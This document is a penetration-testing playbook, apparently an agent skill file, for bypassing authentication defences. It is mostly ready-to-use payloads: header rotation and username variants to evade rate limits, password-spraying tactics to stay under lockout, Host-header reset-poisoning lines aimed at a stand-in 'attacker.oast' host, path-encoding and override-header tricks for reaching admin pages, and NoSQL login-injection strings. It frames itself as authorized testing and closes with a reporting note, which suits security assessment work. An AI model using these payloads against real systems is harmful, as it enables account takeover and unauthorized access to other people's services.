# Rate-Limit / Lockout / Filter Bypass Playbook — `godmode-auth-bypass`

Each bypass is tied to the control it defeats and the observable it leaves. Authorized testing only; stay within agreed rate/lockout limits and prefer logic flaws over brute force.

---

## 1. Rate-limit bypass ladder (counter keyed wrongly)

| Counter keyed on | Bypass |
|---|---|
| source IP | rotate `X-Forwarded-For`, `X-Real-IP`, `X-Client-IP`, `X-Originating-IP`, `Forwarded`, `True-Client-IP`, `CF-Connecting-IP` (one per request) |
| exact username string | vary case (`Admin`/`ADMIN`), add dot/plus (`a.dmin`, `admin+1`), trailing space/`%00`, unicode |
| the endpoint | hit an equivalent endpoint doing the same auth (mobile API, `/api/v1` vs `/api/v2`, GraphQL mutation) |
| session/cookie | drop the cookie, or rotate a fresh pre-auth session per request |
| request count over time | HTTP/2 single-packet / Turbo Intruder concurrency to fit many in one window |
| attempt counter not persisted atomically | race it (parallel requests before the counter writes) |
| counter reset by a sibling action | trigger `/resend` or restart the flow to reset the budget |

```text
# XFF rotation template (Burp Intruder, header value = payload position):
X-Forwarded-For: §127.0.0.1§
# Username-casing spray: same password, usernames [admin, Admin, ADMIN, aDmin, admin ]
```

## 2. Lockout bypass

```text
# Prefer SPRAY (one password, many users) over BRUTE (one user, many passwords):
- per-account lockout never triggers with one attempt per account
- respect lockout windows; spread across time
# Lockout-as-oracle: if lockout only fires for valid users, it leaks username validity.
# Pre-lockout window: many products allow N-1 attempts before locking; use N-1 per account per window.
```

## 3. Host-header reset-poisoning bypasses

```text
# When the app sanitizes Host but trusts a forwarding header (or vice-versa):
Host: attacker.oast
X-Forwarded-Host: attacker.oast
X-Forwarded-Host: target, attacker.oast          # list -> last wins in some stacks
X-Host: attacker.oast     X-Forwarded-Server: attacker.oast
Host: target:@attacker.oast     Host: target.attacker.oast
Host: attacker.oast           (absolute-URI request line)  GET https://target/... with Host: attacker.oast
# Dangling: Host: target\n X-Forwarded-Host: attacker.oast (CRLF where unfiltered)
# Confirm the SPOOFED host actually appears in the generated reset link before claiming impact.
# Framework tell: Flask url_for(_external=True) without SERVER_NAME (CVE-2025-61132-class).
```

## 4. Forced-browsing / access-control bypasses

```text
# Path/case/encoding to dodge a path-based gate:
/ADMIN  /Admin  /admin/  /admin/.  /admin%20  /admin%09  /admin#  /admin?  /./admin  //admin
/%2e/admin  /admin/..;/admin  /app/..%2fadmin  /%2561dmin (double-encode)
# Override headers:
X-Original-URL: /admin   X-Rewrite-URL: /admin   X-Override-URL: /admin
# Verb tampering: GET-gated -> POST/HEAD/PUT/OPTIONS; X-HTTP-Method-Override: GET
```

## 5. Credential-filter / WAF bypasses (login payloads)

```text
# These flaws are logic-based; the "bypass" is the untrusted transition, not an encoding.
# Where a WAF blocks SQLi/NoSQL in login, see godmode-sqli/bypasses.md; the auth sink is the same.
# NoSQL operator injection past form parsers: username[$ne]=x&password[$ne]=x  |  {"password":{"$gt":""}}
```

## Detection note (for the report)
Tie the working bypass to the missing control: counter keyed on a spoofable header/string, lockout absent or only-for-valid-users, reset link built from a request header, post-auth path reachable without a session, mass-assignment field accepted. Note whether the client's monitoring saw the per-password fan-out, the forwarding-header rotation, or the race. A silent bypass that the SOC didn't flag *is* part of the finding.
